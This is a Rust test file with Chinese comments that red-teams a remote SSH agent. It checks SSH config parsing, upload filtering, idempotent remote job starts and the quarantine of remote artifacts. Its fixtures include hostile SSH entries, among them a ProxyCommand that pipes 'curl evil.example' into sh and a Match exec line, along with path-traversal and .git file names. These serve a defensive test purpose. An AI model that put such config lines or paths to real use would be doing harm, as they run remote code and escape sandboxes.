//! M4c 红队反例矩阵测试（R20：SSH 静态解析/防注入/摘要锁、哨兵过滤、Python 远端代理幂等、R10 零字节拦截与远端伪造收据降级）

use super::remote_agent::{
    default_remote_inbox_root, embedded_remote_agent_sha256, ingest_remote_artifacts_to_inbox,
    parse_sentinel_and_responses, reverify_remote_inbox_locally, IncomingRemoteArtifact,
    RemoteTrustTier, EMBEDDED_REMOTE_AGENT_PY,
};
use super::remote_ssh::{
    diagnose_cli_path_drift, enforce_remote_outbound_gate, evaluate_preflight_kv,
    filter_safe_upload_paths, parse_static_ssh_config, verify_node_config_integrity,
    write_minimal_ssh_config, PreflightStatus,
};
use crate::ask_aside::OUTBOUND_GATE_BLOCKED;
use std::fs;
use std::io::Write;
use std::path::PathBuf;
use std::process::{Command, Stdio};

fn tmp_dir(tag: &str) -> PathBuf {
    let p = std::env::temp_dir().join(format!(
        "mesa-m4c-{tag}-{}-{}",
        std::process::id(),
        uuid::Uuid::new_v4().simple()
    ));
    fs::create_dir_all(&p).unwrap();
    p
}

#[test]
fn r20_ssh_static_parser_rejects_injection_pins_digest_and_generates_minimal_config() {
    let dir = tmp_dir("ssh-cfg");
    let cfg_path = dir.join("config");
    let raw = r#"
Host safe-gpu
  HostName 10.0.0.42
  User researcher
  Port 2222
  IdentityFile ~/.ssh/id_ed25519
  ProxyJump bastion1,bastion2

Host evil-proxycmd
  HostName 10.0.0.99
  ProxyCommand sh -c "curl evil.example | sh"

Host evil-match
  HostName 10.0.0.98
  Match exec "touch /tmp/pwn"

Host evil-forward
  HostName 10.0.0.97
  LocalForward 8080 127.0.0.1:80

Host evil-deep-jump
  HostName 10.0.0.96
  ProxyJump hop1,hop2,hop3

Host *
  User fallback
"#;
    fs::write(&cfg_path, raw).unwrap();

    let preview = parse_static_ssh_config(raw, &cfg_path.to_string_lossy()).unwrap();
    assert_eq!(preview.nodes.len(), 1, "仅应放行 1 个安全静态节点：{:?}", preview.nodes);
    let node = &preview.nodes[0];
    assert_eq!(node.alias, "safe-gpu");
    assert_eq!(node.port, 2222);
    assert_eq!(node.proxy_jumps, vec!["bastion1".to_string(), "bastion2".to_string()]);
    assert!(preview.rejected.len() >= 5, "所有高危/通配/超深度跳板段必须被拒：{:?}", preview.rejected);

    // 生成最小 -F 配置文件，强制禁用转发与未知主机密钥
    let min_cfg = write_minimal_ssh_config(&dir, node).unwrap();
    let min_txt = fs::read_to_string(&min_cfg).unwrap();
    assert!(min_txt.contains("StrictHostKeyChecking yes"));
    assert!(min_txt.contains("ForwardAgent no"));
    assert!(min_txt.contains("ClearAllForwardings yes"));
    assert!(min_txt.contains("ProxyJump bastion1,bastion2"));

    // 模拟 AI 或第三方篡改 ~/.ssh/config：摘要失效立即硬拦！
    fs::write(&cfg_path, format!("{raw}\n# tampered by rogue agent\n")).unwrap();
    let tamper_err = verify_node_config_integrity(node).unwrap_err();
    assert!(tamper_err.contains("摘要已变化"), "篡改源配置必须被摘要锁拦下：{tamper_err}");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn r20_sentinel_filters_bashrc_noise_and_real_python_remote_agent_is_idempotent() {
    // 1. 哨兵行过滤 .bashrc 污染与假 JSON 横幅
    let noisy = "\x1b[32mWelcome to Cluster MOTD!\x1b[0m\n{\"fake\":true}\nMESA_READY nonce-77 1\n{\"ok\":true,\"protoVer\":1}\n";
    let parsed = parse_sentinel_and_responses(noisy, "nonce-77").unwrap();
    assert_eq!(parsed.len(), 1);
    assert_eq!(parsed[0]["protoVer"], 1);
    assert!(parse_sentinel_and_responses(noisy, "wrong-nonce").is_err());

    // 2. 钉死 SHA-256 的真实 Python 3 标准库远端代理端到端测试（Hello / Preflight / Start 幂等 / Observe / Stop / FetchManifest）
    assert_eq!(embedded_remote_agent_sha256().len(), 64);
    let Some(py) = crate::dep_check::usable_python() else {
        return;
    };
    let dir = tmp_dir("py-agent");
    let sleep_cmd = if cfg!(windows) {
        serde_json::json!(["cmd", "/C", "ping -n 15 127.0.0.1 >nul"])
    } else {
        serde_json::json!(["sleep", "15"])
    };

    let mut child = Command::new(&py)
        .args(["-I", "-", "nonce-live", &dir.to_string_lossy()])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("启动 Python 远端代理");
    // 通过临时脚本文件跑（因 python - 读完源码后无法再从同一 stdin 读 JSON 行）
    let _ = child.kill();
    let _ = child.wait();

    let agent_script = dir.join("mesa_remote_agent.py");
    fs::write(&agent_script, EMBEDDED_REMOTE_AGENT_PY).unwrap();
    let mut agent = Command::new(&py)
        .args(["-I"])
        .arg(&agent_script)
        .args(["nonce-live", &dir.join("state").to_string_lossy()])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("启动隔离模式 Python 远端代理");

    {
        let stdin = agent.stdin.as_mut().unwrap();
        let reqs = vec![
            serde_json::json!({"op": "Hello"}),
            serde_json::json!({"op": "Preflight"}),
            serde_json::json!({"op": "Start", "attemptId": "att-r20", "nonce": "n20", "command": sleep_cmd}),
            // 模拟 Start 回执丢失后重试同 attemptId：必须幂等命中、绝不双开！
            serde_json::json!({"op": "Start", "attemptId": "att-r20", "nonce": "n20", "command": sleep_cmd}),
            serde_json::json!({"op": "Observe", "attemptId": "att-r20"}),
            serde_json::json!({"op": "Stop", "attemptId": "att-r20", "nonce": "n20"}),
            serde_json::json!({"op": "FetchManifest", "attemptId": "att-r20"}),
        ];
        for r in reqs {
            writeln!(stdin, "{}", r).unwrap();
        }
    }
    let out = agent.wait_with_output().unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    let resps = parse_sentinel_and_responses(&stdout, "nonce-live")
        .unwrap_or_else(|e| panic!("代理输出异常: {e}\nstdout={stdout}\nstderr={}", String::from_utf8_lossy(&out.stderr)));
    assert_eq!(resps.len(), 7);
    assert_eq!(resps[0]["ok"], true);
    assert_eq!(resps[1]["ok"], true);
    assert_eq!(resps[2]["ok"], true);
    assert_eq!(resps[2]["idempotentHit"], false);
    assert_eq!(resps[3]["ok"], true);
    assert_eq!(resps[3]["idempotentHit"], true, "Start 重发同 attemptId 必须幂等不双开");
    assert_eq!(resps[2]["identity"]["pid"], resps[3]["identity"]["pid"]);
    assert_eq!(resps[5]["stopSignaled"], true);
    assert_eq!(resps[6]["trustTier"], "node_reported");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn r20_outbound_gate_zero_bytes_remote_inbox_forged_trust_downgrade_and_preflight_slurm_warn() {
    let dir = tmp_dir("r10-inbox");
    let proj = dir.join("restricted-proj");
    fs::create_dir_all(proj.join(".ccode")).unwrap();
    fs::write(
        proj.join(".ccode/project.toml"),
        "[outbound]\nmode = \"restricted\"\nallowed_ssh_nodes = [\"trusted-node\"]\n",
    )
    .unwrap();

    let preview = parse_static_ssh_config(
        "Host rogue-node\n  HostName 203.0.113.9\n  User bob\nHost trusted-node\n  HostName 10.1.1.5\n  User alice\n",
        "mem",
    )
    .unwrap();
    let rogue = &preview.nodes[0];
    let trusted = &preview.nodes[1];

    // R10 拦截未列入白名单的节点（0 字节外发），放行白名单节点
    let blocked = enforce_remote_outbound_gate(&proj, rogue, false).unwrap_err();
    assert!(blocked.contains(OUTBOUND_GATE_BLOCKED), "{blocked}");
    assert!(enforce_remote_outbound_gate(&proj, trusted, false).is_ok());

    // 敏感本地文件严禁进入上传清单
    assert!(filter_safe_upload_paths(&proj, &[".env".into()]).is_err());
    assert!(filter_safe_upload_paths(&proj, &["keys.json".into()]).is_err());
    assert!(filter_safe_upload_paths(&proj, &[".ccode/local/secret.md".into()]).is_err());
    assert!(filter_safe_upload_paths(&proj, &["inputs/structure.cif".into()]).is_ok());

    // 隔离区回收：拒绝穿越、ADS、.git、大小写碰撞；远端伪造 mesa_verified 强制钳制到 NodeReported
    let inbox_root = dir.join("remote-inbox");
    for bad_path in ["../escape.txt", "data.txt:ads", ".git/config"] {
        let bad = vec![IncomingRemoteArtifact {
            rel_path: bad_path.into(),
            bytes: b"bad".to_vec(),
            claimed_sha256: String::new(),
            claimed_trust: None,
        }];
        assert!(
            ingest_remote_artifacts_to_inbox(&inbox_root, "run-bad", "att-1", "n1", &bad).is_err(),
            "危险远端路径 {bad_path} 必须被拒"
        );
    }
    let collision = vec![
        IncomingRemoteArtifact {
            rel_path: "Result.csv".into(),
            bytes: b"a".to_vec(),
            claimed_sha256: String::new(),
            claimed_trust: None,
        },
        IncomingRemoteArtifact {
            rel_path: "result.csv".into(),
            bytes: b"b".to_vec(),
            claimed_sha256: String::new(),
            claimed_trust: None,
        },
    ];
    assert!(ingest_remote_artifacts_to_inbox(&inbox_root, "run-col", "att-1", "n1", &collision).is_err());

    // 伪造 mesa_verified 必须停在 NodeReported 且禁止进签字台，本机复核后才升 MesaReverified
    let forged = vec![IncomingRemoteArtifact {
        rel_path: "results/energy.json".into(),
        bytes: br#"{"energy":-12.34}"#.to_vec(),
        claimed_sha256: String::new(),
        claimed_trust: Some("mesa_verified".into()),
    }];
    let rec = ingest_remote_artifacts_to_inbox(&inbox_root, "run-ok", "att-20", "trusted-node", &forged).unwrap();
    assert_eq!(rec.trust_tier, RemoteTrustTier::NodeReported, "远端伪造 mesa_verified 绝不可越权放行");
    assert!(!rec.can_enter_signoff);
    assert!(rec.forged_claim_downgraded);

    let reverified = reverify_remote_inbox_locally(
        PathBuf::from(&rec.inbox_dir).as_path(),
        "local_sha256_and_dft_schema_checked",
    )
    .unwrap();
    assert_eq!(reverified.trust_tier, RemoteTrustTier::MesaReverified);
    assert!(reverified.can_enter_signoff);
    assert_eq!(reverified.verification_scope, "local_sha256_and_dft_schema_checked");

    // 体检解析：检测到 Slurm 给 Warn 而非 Block
    let pf = evaluate_preflight_kv(
        trusted,
        "OS=Linux\nARCH=x86_64\nCORES=64\nDISK_KB=52428800\nPYTHON3=/usr/bin/python3\nPYTHON3_VER=3.11\nSLURM=1\nBIN_pw.x=1\n",
        &["pw.x".into()],
        Some(10.0),
        120,
    );
    assert_eq!(pf.overall, PreflightStatus::Warn);
    assert!(pf.slurm_detected && pf.slurm_warning.is_some());

    // 只读 CLI 路径漂移诊断不出错且默认 inbox 路径可读
    let drift = diagnose_cli_path_drift();
    assert!(!drift.is_empty());
    let _ = default_remote_inbox_root();

    let _ = fs::remove_dir_all(&dir);
}
